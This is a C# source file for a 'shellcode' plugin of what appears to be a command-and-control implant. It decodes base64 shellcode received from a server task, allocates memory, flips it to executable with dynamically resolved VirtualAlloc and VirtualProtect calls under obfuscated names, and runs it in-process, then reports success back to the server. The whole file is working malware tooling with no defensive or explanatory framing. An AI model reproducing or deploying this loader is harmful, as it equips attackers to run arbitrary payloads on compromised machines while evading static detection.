using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Invoker.Dynamic;

namespace Agent
{
    internal sealed class ShellcodeOutput
    {
        [JsonPropertyName("executed")]
        public bool Executed { get; set; }

        [JsonPropertyName("size")]
        public int Size { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(ShellcodeOutput))]
    internal partial class ShellcodeJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IPlugin
    {
        public string Name => "shellcode";
        private delegate void BufferDelegate();
        private enum MemoryProtection : UInt32
        {
            PAGE_EXECUTE = 0x00000010,
            PAGE_EXECUTE_READ = 0x00000020,
            PAGE_EXECUTE_READWRITE = 0x00000040,
            PAGE_EXECUTE_WRITECOPY = 0x00000080,
            PAGE_NOACCESS = 0x00000001,
            PAGE_READONLY = 0x00000002,
            PAGE_READWRITE = 0x00000004,
            PAGE_WRITECOPY = 0x00000008,
            PAGE_GUARD = 0x00000100,
            PAGE_NOCACHE = 0x00000200,
            PAGE_WRITECOMBINE = 0x00000400
        }
        private delegate bool VPDelegate(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
        private delegate IntPtr VADelegate(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
        private delegate IntPtr CTTFDelegate (IntPtr lpParameter);
        private delegate IntPtr CFDelegate(int dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter);

        private IMessageManager messageManager { get; set; }
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
        }
        public async Task Execute(ServerJob job)
        {
            try
            {
                List<string> resolvFuncs = new List<string>()
                {
                    "vp",
                    "va"
                };

                if (!Resolver.TryResolveFuncs(resolvFuncs, "k32", out var err))
                {
                    messageManager.WriteError(job.task.id, err, "resolve_error");
                    return;
                }

                ShellcodeArgs? args;
                try
                {
                    args = WireJson.Deserialize<ShellcodeArgs>(job.task.parameters);
                }
                catch (Exception e)
                {
                    messageManager.WriteError(job.task.id, $"Failed to parse arguments: {e.Message}", "invalid_arguments");
                    return;
                }

                if (args is null)
                {
                    messageManager.WriteError(job.task.id, "Invalid arguments.", "invalid_arguments");
                    return;
                }

                if (!args.Validate())
                {
                    messageManager.WriteError(job.task.id, "Missing Shellcode Bytes", "invalid_arguments");
                    return;
                }

                byte[] buffer;
                try
                {
                    buffer = Convert.FromBase64String(args.asm);
                }
                catch (Exception e)
                {
                    messageManager.WriteError(job.task.id, $"Failed to decode Base64 bytes: {e.Message}", "invalid_base64");
                    return;
                }

                object[] vaParams = new object[] { IntPtr.Zero, (uint)buffer.Length, (uint)0x1000, (uint)0x04 };
                IntPtr bufAddr = Generic.InvokeFunc<IntPtr>(Resolver.GetFunc("va"), typeof(VADelegate), ref vaParams);

                if (bufAddr == IntPtr.Zero)
                {
                    messageManager.WriteError(job.task.id, $"VirtualAlloc failed ({Marshal.GetLastPInvokeError()})", "virtual_alloc_failed");
                    return;
                }

                Marshal.Copy(buffer, 0, bufAddr, buffer.Length);

                uint oldProtect = 0;
                object[] vpParams = new object[] { bufAddr, (UIntPtr)buffer.Length, (uint)0x20, oldProtect };

                bool result = Generic.InvokeFunc<bool>(Resolver.GetFunc("vp"), typeof(VPDelegate), ref vpParams);
                if (!result)
                {
                    messageManager.WriteError(job.task.id, $"VirtualProtect failed ({Marshal.GetLastPInvokeError()})", "virtual_protect_failed");
                    return;
                }

                // Create a delegate to the shellcode
                BufferDelegate shellcodeDelegate = (BufferDelegate)Marshal.GetDelegateForFunctionPointer(bufAddr, typeof(BufferDelegate));
                shellcodeDelegate.Invoke();
                messageManager.WriteJson(
                    job.task.id,
                    new ShellcodeOutput
                    {
                        Executed = true,
                        Size = buffer.Length,
                    },
                    ShellcodeJsonContext.Default.ShellcodeOutput,
                    MessageManagerExtensions.CreateEventMap("ac", $"Executed in-process buffer ({buffer.Length} bytes)"),
                    completed: true,
                    status: "success");
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, e.ToString(), "shellcode_execution_error");
            }
        }
    }
}